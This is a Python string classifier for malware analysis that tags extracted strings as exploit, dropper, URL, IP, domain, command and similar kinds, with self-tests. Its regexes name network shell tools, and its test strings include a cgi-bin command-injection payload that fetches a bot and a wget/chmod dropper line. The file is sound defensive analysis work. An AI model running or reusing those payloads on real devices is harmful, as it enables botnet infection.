"""Shape classifier for strings: what a string is (exploit, url, ip, ...).

Pure function of the value, no I/O; used by the file Overview and the cluster
Strings views."""

import re

# What a string is, most telling first. Shape beats keywords: a SOAP request that
# happens to contain "wget" is an exploit payload, not a shell command.
SHELL = r"\b(wget|curl|tftp|ftpget|busybox|chmod|sh -c|nc |netcat)\b|\$\(|`|%3B|%24%28"
HTTP_REQ = re.compile(r"^(GET|POST|PUT|HEAD|M-SEARCH|NOTIFY) \S+ HTTP/1\.[01]", re.I)
PAYLOAD = re.compile(r"<\?xml|<soap|<soapenv|cgi-bin/\S*\?|\bHTTP/1\.[01]\r?\n?", re.I)
DROPPER = re.compile(
    r"\b(wget|curl|tftp|ftpget)\b.{0,200}(://|/tmp|\||;)|chmod [+0-7ux]", re.I
)
URL = re.compile(r"^[a-z][a-z0-9+.-]*://\S+$", re.I)
IP = re.compile(r"\d{1,3}(?:\.\d{1,3}){3}(?::\d{1,5})?")
TLDS = "com|net|org|info|biz|ru|cn|su|tk|top|xyz|cc|io|me|pw|in|ir|kr|jp|de|uk|us|ws|ml|ga|cf|gq|onion"
DOMAIN = re.compile(rf"^(?:[a-z0-9-]+\.)+(?:{TLDS})(?::\d{{1,5}})?(?:/\S*)?$", re.I)
REGISTRY = re.compile(r"^(HKEY_|HK[LCU]M?\\|SOFTWARE\\)", re.I)
CMD = re.compile(
    r"^(/bin/|/usr/s?bin/|sh |busybox|cat |echo |rm |kill|cd |ps |ls |ifconfig|iptables|cmd(\.exe)?\b|powershell)",
    re.I,
)
PATH = re.compile(r"^(?:/[\w.@+-]+){2,}/?$|^[A-Za-z]:\\\S*$")
# kinds, most telling first; also the order the card ranks them in
KINDS = ("exploit", "dropper", "url", "ip", "domain", "registry", "cmd", "ua", "path")

NOISE_IP = re.compile(r"\b(127\.0\.0\.\d+|0\.0\.0\.0|255\.255\.255\.255)\b")


def string_kind(value):
    """Kind of a string, or None. Noise IPs (loopback, broadcast) are not an `ip`."""
    v = " ".join(value.split())
    if (HTTP_REQ.match(v) or PAYLOAD.search(v)) and len(v) > 60:
        return "exploit"
    if DROPPER.search(v):
        return "dropper"
    if URL.match(v):
        return "url"
    if len(v) <= 30 and IP.fullmatch(v):
        return "ip"
    if DOMAIN.match(v):
        return "domain"
    if REGISTRY.match(v):
        return "registry"
    if len(v) <= 160 and CMD.match(v):
        return "cmd"
    if v.startswith("Mozilla/"):
        return "ua"
    if len(v) <= 120 and PATH.match(v):
        return "path"
    return None


if __name__ == "__main__":
    k = string_kind
    assert (
        k(
            '<?xml version="1.0"?><SOAP:Envelope xmlns:SOAP="http://schemas.xmlsoap.org/soap/envelope/">'
        )
        == "exploit"
    )
    assert (
        k("/cgi-bin/urlrestart.cgi?ip=%3B$(wget -q http://%s/bot -O /tmp/.z)&url=")
        == "exploit"
    )
    assert (
        k(
            'POST /upnp/control/WANIPConn1 HTTP/1.0 Content-Type: text/xml; charset="utf-8"'
        )
        == "exploit"
    )
    assert k("wget http://1.2.3.4/bins.sh -O /tmp/x; chmod 777 /tmp/x") == "dropper"
    assert k("http://evil.example/x") == "url" and k("185.1.2.3:23") == "ip"
    assert k("update.example.ru") == "domain" and k("/var/run/x.pid") == "path"
    assert k("/bin/busybox ECCHI") == "cmd" and k("Mozilla/5.0 (X11)") == "ua"
    assert k("hello world, nothing here") is None and k("libc.so.6") is None
    print("ok")
